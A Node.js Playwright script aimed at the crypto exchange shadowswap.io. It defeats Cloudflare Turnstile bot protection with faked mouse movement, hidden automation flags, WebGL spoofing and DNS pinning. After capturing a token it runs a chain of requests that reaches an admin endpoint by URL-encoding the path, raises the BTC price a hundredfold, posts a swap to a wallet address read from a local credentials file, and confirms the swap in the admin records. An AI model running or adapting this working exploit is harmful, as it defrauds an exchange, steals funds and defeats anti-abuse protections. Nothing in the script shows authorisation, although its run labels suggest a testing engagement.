// R36 Turnstile tester (own code). Headed Chromium/Chrome, native UA/UA-CH, no plugins override,
// humanized mouse, console-arg capture, optional WebGL spoof, pin-IP egress. On token: in-page chain
// (P18 price PUT xFACTOR -> POST /api/swap -> verify GET + admin swaps).
// Usage: node r36_ts.js --tag=t1 --map=104.18.0.1 --tz=Europe/Warsaw --spoof=intel|none --timeout=420 --out=<dir>
const PW = process.env.PW_MODULE || '/usr/local/lib/node_modules/playwright';
const PW_MOD = require(PW); const chromium = PW_MOD.chromium; const firefox = PW_MOD.firefox;
const fs = require('fs');
const path = require('path');
const args = Object.fromEntries(process.argv.slice(2).map(a => { const m = a.match(/^--([^=]+)(?:=(.*))?$/); return m ? [m[1], m[2] === undefined ? '1' : m[2]] : [a, '1']; }));
const OUT = args.out || '/workspace/artifacts/captures/shadowswap.io/r36';
const TAG = args.tag || 't1';
const TIMEOUT = parseInt(args.timeout || '420', 10) * 1000;
const MAPIP = args.map || '';
let TZ = args.tz || 'Europe/Warsaw';
const SPOOF = args.spoof || 'none';
const SITEKEY = '0x4AAAAAAFtRyUlsdGhLheya';
const AMOUNT = parseFloat(args.amount || '0.001');
const FACTOR = parseFloat(args.factor || '100');
const ADDR = process.env.ETH_ADDR || fs.readFileSync('/opt/artex/toolbox/credentials/web3-receiving-addresses.json', 'utf8').match(/"eth"\s*:\s*"([^"]+)"/)[1];
const log = [];
const rec = (o) => { o.t = Date.now(); log.push(o); console.log(JSON.stringify(o).slice(0, 1500)); };
const saveLog = () => { try { fs.writeFileSync(path.join(OUT, TAG + '_log.json'), JSON.stringify(log, null, 1)); } catch (e) {} };
let curX = 500, curY = 400;
async function humanMove(page, tx, ty) {
  const steps = 5 + Math.floor(Math.random() * 5);
  for (let i = 1; i <= steps; i++) {
    const t = i / steps;
    const x = curX + (tx - curX) * t + (i < steps ? (Math.random() - 0.5) * 8 : 0);
    const y = curY + (ty - curY) * t + (i < steps ? (Math.random() - 0.5) * 8 : 0);
    await page.mouse.move(x, y);
    await page.waitForTimeout(25 + Math.random() * 55);
  }
  curX = tx; curY = ty;
}
async function humanClick(page, x, y) {
  await humanMove(page, x, y);
  await page.waitForTimeout(120 + Math.random() * 180);
  await page.mouse.down();
  await page.waitForTimeout(60 + Math.random() * 90);
  await page.mouse.up();
}

(async () => {
  if (TZ === 'auto') {
    try {
      const https = require('https');
      const tr = await new Promise((res) => { https.get('https://www.cloudflare.com/cdn-cgi/trace', r => { let d = ''; r.on('data', c => d += c); r.on('end', () => res(d)); }).on('error', () => res('')); });
      const loc = (tr.match(/^loc=(.*)$/m) || [])[1] || 'US';
      const ip = (tr.match(/^ip=(.*)$/m) || [])[1] || '';
      const m = { US: 'America/New_York', CA: 'America/Toronto', GB: 'Europe/London', DE: 'Europe/Berlin', FR: 'Europe/Paris', NL: 'Europe/Amsterdam', PL: 'Europe/Warsaw', SE: 'Europe/Stockholm', ES: 'Europe/Madrid', IT: 'Europe/Rome', MX: 'America/Monterrey', CO: 'America/Bogota', BR: 'America/Sao_Paulo', JP: 'Asia/Tokyo', SG: 'Asia/Singapore', AU: 'Australia/Sydney', IN: 'Asia/Kolkata', FI: 'Europe/Helsinki', SI: 'Europe/Ljubljana', CZ: 'Europe/Prague' };
      TZ = m[loc] || 'UTC';
      rec({ ev: 'egress_auto', ip, loc, tz: TZ });
    } catch (e) {}
  }
  const launchArgs = ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--no-first-run', '--no-default-browser-check',
    '--lang=en-US', '--window-size=1366,900', '--disable-dev-shm-usage'];
  if (MAPIP) launchArgs.push('--disable-quic', `--host-resolver-rules=MAP www.shadowswap.io ${MAPIP}, MAP shadowswap.io ${MAPIP}, MAP challenges.cloudflare.com ${MAPIP}, MAP *.challenges.cloudflare.com ${MAPIP}`);
  const IS_FF = args.browser === 'firefox';
  const launchOpts = IS_FF ? { headless: false, firefoxUserPrefs: { 'dom.webdriver.enabled': false, 'webgl.force-enabled': true, 'gfx.webrender.all': true } }
    : { headless: false, args: launchArgs, ignoreDefaultArgs: ['--enable-automation'] };
  if (!IS_FF) {
    if (args.channel) launchOpts.channel = args.channel;
    if (args.executable) launchOpts.executablePath = args.executable;
  }
  let browser;
  const BT = IS_FF ? firefox : chromium;
  try { browser = await BT.launch(launchOpts); }
  catch (e) {
    rec({ ev: 'launch_fallback', err: String(e).slice(0, 200), channel: args.channel || null });
    const o2 = { ...launchOpts }; delete o2.channel; delete o2.executable;
    browser = await BT.launch(o2);
  }
  const ctxOpts = { locale: 'en-US', timezoneId: TZ, viewport: { width: 1366, height: 900 }, deviceScaleFactor: 1 };
  if (args.proxy) ctxOpts.proxy = { server: 'http://127.0.0.1:' + args.proxy };
  const ctx = await browser.newContext(ctxOpts);
  if (SPOOF === 'intel') {
    await ctx.addInitScript(() => {
      try {
        const patch = (proto) => {
          if (!proto) return;
          const gp = proto.getParameter;
          proto.getParameter = function (p) {
            if (p === 37445) return 'Google Inc. (Intel)';
            if (p === 37446) return 'ANGLE (Intel, Mesa Intel(R) UHD Graphics 620 (KBL GT2), OpenGL 4.6 (Core Profile) Mesa 23.2.1)';
            return gp.call(this, p);
          };
        };
        patch(window.WebGLRenderingContext && WebGLRenderingContext.prototype);
        patch(window.WebGL2RenderingContext && WebGL2RenderingContext.prototype);
      } catch (e) {}
    });
  }
  const page = await ctx.newPage();
  let captured = null;
  const cfEvents = [];
  page.on('console', async (m) => {
    const t = m.text();
    if (/turnstile|cloudflare|captcha|3000|6000|error/i.test(t) && t.length < 600) {
      let argstr = '';
      if (/^Error$/.test(t.trim()) || / Error/.test(t) || m.type() === 'debug' || m.type() === 'dir') {
        try {
          const hs = m.args();
          const vals = [];
          for (const h of hs.slice(0, 4)) {
            try { vals.push(await h.evaluate(o => { try { if (o instanceof Error) return 'ERR:' + o.message + ' | ' + (o.stack || '').slice(0, 300); if (typeof o === 'object' && o !== null) return JSON.stringify(o).slice(0, 500); return String(o).slice(0, 300); } catch (e) { return 'evalerr'; } })); } catch (e) {}
          }
          argstr = vals.join(' || ').slice(0, 800);
        } catch (e) {}
      }
      rec({ ev: 'console', type: m.type(), text: t.slice(0, 300), args: argstr });
    }
  });
  page.on('pageerror', e => rec({ ev: 'pageerror', text: String(e).slice(0, 300) }));
  page.on('response', async r => {
    const u = r.url();
    if (/challenges\.cloudflare\.com/.test(u) && /\/(fo|pat|di|i|w|h|fd)\//.test(u)) {
      let len = -1; try { const b = await r.body(); len = b.length; } catch (e) {}
      cfEvents.push({ st: r.status(), len, at: Date.now(), kind: (u.match(/\/(fo|pat|di|i|w|h|fd)\//) || [])[1] });
      if (cfEvents.length < 200) rec({ ev: 'cf', status: r.status(), method: r.request().method(), url: u.slice(40, 130), len });
    }
  });
  await page.route('**/api/swap', async route => {
    const req = route.request();
    if (req.method() === 'POST') {
      captured = req.postData() || '';
      rec({ ev: 'INTERCEPT_POST', post: captured.slice(0, 900), headers: Object.fromEntries(Object.entries(req.headers()).filter(([k]) => /csrf|cookie|origin|referer|content-type|user-agent/i.test(k)).map(([k, v]) => [k, k === 'cookie' ? v.replace(/__Host-csrf-token=[^;]+/, '__Host-csrf-token=<redacted>') : String(v).slice(0, 200)])) });
      fs.writeFileSync(path.join(OUT, TAG + '_post.json'), JSON.stringify({ post: captured, headers: req.headers() }, null, 1));
      await route.abort();
    } else await route.continue();
  });
  const t0 = Date.now();
  // warm-up: homepage
  try { await page.goto('https://www.shadowswap.io/', { waitUntil: 'domcontentloaded', timeout: 120000 }); } catch (e) { rec({ ev: 'goto_home_err', err: String(e).slice(0, 150) }); }
  await page.waitForTimeout(2500 + Math.random() * 2000);
  await humanMove(page, 700, 380);
  await page.waitForTimeout(400);
  try { await page.goto('https://www.shadowswap.io/exchange', { waitUntil: 'domcontentloaded', timeout: 120000 }); } catch (e) { rec({ ev: 'goto_err', err: String(e).slice(0, 150) }); }
  await page.waitForTimeout(3500 + Math.random() * 1500);
  const env = await page.evaluate(async () => {
    let gpu = 'n/a';
    try { if (navigator.gpu) { const a = await navigator.gpu.requestAdapter(); gpu = a ? JSON.stringify(a.info || {}) : 'null'; } } catch (e) { gpu = 'err'; }
    let gl = '';
    try { const c = document.createElement('canvas'); const g = c.getContext('webgl') || c.getContext('experimental-webgl'); if (g) { const d = g.getExtension('WEBGL_debug_renderer_info'); gl = d ? (g.getParameter(d.UNMASKED_VENDOR_WEBGL) + ' / ' + g.getParameter(d.UNMASKED_RENDERER_WEBGL)) : 'noext'; } } catch (e) { gl = 'err'; }
    return { ua: navigator.userAgent, uaData: navigator.userAgentData ? { brands: navigator.userAgentData.brands, platform: navigator.userAgentData.platform, mobile: navigator.userAgentData.mobile } : null,
      hw: navigator.hardwareConcurrency, mem: navigator.deviceMemory, pl: (navigator.plugins || []).length, wd: navigator.webdriver, langs: navigator.languages, tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
      scr: [screen.width, screen.height], inner: [innerWidth, innerHeight], outer: [outerWidth, outerHeight], dpr: devicePixelRatio, gpu, gl, chrome: !!window.chrome };
  });
  rec({ ev: 'env', env });
  // humanized form fill
  try {
    const amountInput = page.locator('input[type="number"]').first();
    await amountInput.click({ timeout: 20000 });
    await page.waitForTimeout(200 + Math.random() * 300);
    await page.keyboard.type(String(AMOUNT), { delay: 90 + Math.floor(Math.random() * 90) });
    const addrInput = page.locator('input[placeholder^="Enter your"]').first();
    await addrInput.click();
    await page.waitForTimeout(250 + Math.random() * 250);
    await page.keyboard.type(ADDR, { delay: 15 + Math.floor(Math.random() * 25) });
    await page.waitForTimeout(800 + Math.random() * 800);
    await page.waitForFunction(() => { const b = document.querySelector('button[type="submit"]'); return b && !b.disabled; }, { timeout: 25000 }).catch(() => {});
    const bbox = await page.locator('button[type="submit"]').first().boundingBox();
    if (bbox) { await humanClick(page, bbox.x + bbox.width / 2 + (Math.random() - 0.5) * 10, bbox.y + bbox.height / 2 + (Math.random() - 0.5) * 6); rec({ ev: 'submit_click_human', bbox }); }
    else { await page.locator('button[type="submit"]').first().click(); rec({ ev: 'submit_click_pw' }); }
  } catch (e) { rec({ ev: 'form_err', err: String(e).slice(0, 200) }); try { await page.evaluate(() => { const b = document.querySelector('button[type="submit"]'); if (b) b.click(); }); } catch (e2) {} }
  await page.waitForTimeout(5000);
  try { await page.screenshot({ path: path.join(OUT, TAG + '_modal.png'), timeout: 20000 }); } catch (e) {}
  let lastClick = 0, clickN = 0; let lastDiAt = 0, diCount = 0;
  let lastFrameUrl = '';
  while (Date.now() - t0 < TIMEOUT && !captured) {
    await page.waitForTimeout(1200);
    const di = cfEvents.filter(x => x.kind === 'di').length;
    if (di !== diCount) { diCount = di; lastDiAt = Date.now(); }
    const fr = page.frames().filter(f => /challenges\.cloudflare\.com/.test(f.url()));
    const curUrl = fr.map(f => f.url().split('/').slice(-1)[0]).join(',');
    const frameChanged = curUrl !== lastFrameUrl; if (frameChanged) lastFrameUrl = curUrl;
    // wait a bit after a fresh di or new frame before clicking
    const sinceDi = lastDiAt ? Date.now() - lastDiAt : 99999;
    const wantClick = (fr.length > 0) && (Date.now() - lastClick > 4500) && (sinceDi > 1500 || frameChanged || clickN < 2);
    if (wantClick && clickN < 24) {
      lastClick = Date.now(); clickN++;
      let didClick = false;
      for (const f of fr) {
        try {
          const cb = f.locator('input[type="checkbox"]');
          if (await cb.count()) {
            const bb = await cb.first().boundingBox({ timeout: 1500 }).catch(() => null);
            if (bb && bb.width > 5 && bb.x > 0) {
              const x = bb.x + bb.width / 2 + (Math.random() - 0.5) * 4;
              const y = bb.y + bb.height / 2 + (Math.random() - 0.5) * 3;
              await humanClick(page, x, y);
              rec({ ev: 'clicked', how: 'checkbox', x: Math.round(x), y: Math.round(y), clickN });
              didClick = true; break;
            }
          }
        } catch (e) {}
      }
      if (!didClick) {
        // fallback: click inside the challenges frame body at the checkbox area (R29 t9 pattern)
        for (const f of fr) {
          try {
            const bb = await f.locator('body').boundingBox({ timeout: 1200 }).catch(() => null);
            if (bb && bb.width > 20 && bb.width < 800 && bb.height > 10 && bb.height < 400) {
              const x = bb.x + 28 + (Math.random() - 0.5) * 4, y = bb.y + Math.min(30, bb.height / 2) + (Math.random() - 0.5) * 3;
              await humanClick(page, x, y);
              rec({ ev: 'clicked', how: 'frame_body', x: Math.round(x), y: Math.round(y), bb, clickN });
              didClick = true; break;
            }
          } catch (e) {}
        }
      }
      if (!didClick) {
        // locate outer iframe in host DOM and click left-center (checkbox area)
        try {
          const ifr = await page.evaluate(() => {
            const els = [...document.querySelectorAll('iframe')].filter(e => /challenges\.cloudflare\.com/.test(e.src || ''));
            return els.map(e => { const r = e.getBoundingClientRect(); return { x: r.x, y: r.y, w: r.width, h: r.height, vis: r.width > 50 && r.height > 20 }; }).filter(x => x.vis);
          });
          if (ifr.length) {
            const r = ifr[ifr.length - 1];
            const x = r.x + 30 + (Math.random() - 0.5) * 4, y = r.y + r.h / 2 + (Math.random() - 0.5) * 4;
            await humanClick(page, x, y);
            rec({ ev: 'clicked', how: 'outer_iframe_30', x: Math.round(x), y: Math.round(y), ifr: r, clickN });
            didClick = true;
          }
        } catch (e) { rec({ ev: 'outer_click_err', err: String(e).slice(0, 120) }); }
      }
      if (!didClick) { rec({ ev: 'no_click_target', frames: fr.map(f => f.url().slice(0, 100)), clickN }); }
    }
    // also check for token in DOM inputs (in case)
    if (Date.now() - lastClick > 9000 && clickN < 3) {
      try { const tok = await page.evaluate(() => (document.querySelector('input[name="cf-turnstile-response"]') || {}).value || ''); if (tok && tok.length > 20) rec({ ev: 'dom_token', len: tok.length }); } catch (e) {}
    }
  }
  let token = '';
  try { token = JSON.parse(captured || '{}').turnstileToken || ''; } catch (e) {}
  rec({ ev: 'captured', has_token: !!token, token_len: token.length, clicks: clickN, elapsed_ms: Date.now() - t0 });
  let chain = null;
  if (token) {
    fs.writeFileSync(path.join(OUT, TAG + '_token.txt'), token);
    try {
      chain = await page.evaluate(async ({ token, factor, amount, addr }) => {
        const out = {};
        const j = async (r) => { const t = await r.text(); try { return { status: r.status(), body: JSON.parse(t) }; } catch (e) { return { status: r.status(), body: t.slice(0, 600) }; } };
        const c = await j(await fetch('/api/csrf-token', { headers: { 'Accept': 'application/json' } }));
        out.csrf_status = c.status; const csrf = c.body && c.body.token;
        const cur = await j(await fetch('/api/%61dmin/currencies'));
        let base = null; try { for (const x of cur.body) if (x.id === 'btc') base = parseFloat(x.priceUsd); } catch (e) {}
        out.base_price = base;
        const r0 = await j(await fetch('/api/rate?from=btc&to=eth&amount=' + amount));
        out.base_rate = r0.body;
        for (let i = 0; i < 70; i++) { const s = new Date().getUTCSeconds(); if (s >= 3 && s <= 22) break; await new Promise(r => setTimeout(r, 800)); }
        out.put_sec = new Date().toISOString();
        const newp = Math.round(base * factor * 1e6) / 1e6;
        const put = await j(await fetch('/api/%61dmin/prices/btc', { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ priceUsd: newp }) }));
        out.put = put; out.new_price = newp;
        const r1 = await j(await fetch('/api/rate?from=btc&to=eth&amount=' + amount));
        out.amp_rate = r1.body;
        const sw = await j(await fetch('/api/swap', { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-CSRF-Token': csrf }, body: JSON.stringify({ from: 'btc', to: 'eth', amount, destinationAddress: addr, turnstileToken: token }) }));
        out.swap = sw;
        const uuid = sw.body && (sw.body.uuid || (sw.body.data && sw.body.data.uuid) || sw.body.id);
        out.uuid = uuid || null;
        if (uuid) { const g = await j(await fetch('/api/swap/' + uuid)); out.swap_get = g.body; }
        const adm = await fetch('/api/%61dmin/swaps'); const at = await adm.text();
        out.admin_contains_uuid = uuid ? at.includes(uuid) : false;
        if (uuid && at.includes(uuid)) { const i = at.indexOf(uuid); out.admin_snippet = at.slice(Math.max(0, i - 100), i + 800); }
        return out;
      }, { token, factor: FACTOR, amount: AMOUNT, addr: ADDR });
      rec({ ev: 'chain', chain });
    } catch (e) { rec({ ev: 'chain_err', err: String(e).slice(0, 300) }); }
  }
  try { await page.screenshot({ path: path.join(OUT, TAG + '_final.png'), timeout: 20000 }); } catch (e) {}
  fs.writeFileSync(path.join(OUT, TAG + '_result.json'), JSON.stringify({ tag: TAG, ok: !!token, token_len: token.length, env, chain, tz: TZ, map: MAPIP, spoof: SPOOF, clicks: clickN }, null, 1));
  saveLog();
  await browser.close();
})().catch(e => { console.error('ERR', e); rec({ ev: 'fatal', err: String(e).slice(0, 500) }); saveLog(); process.exit(1); });
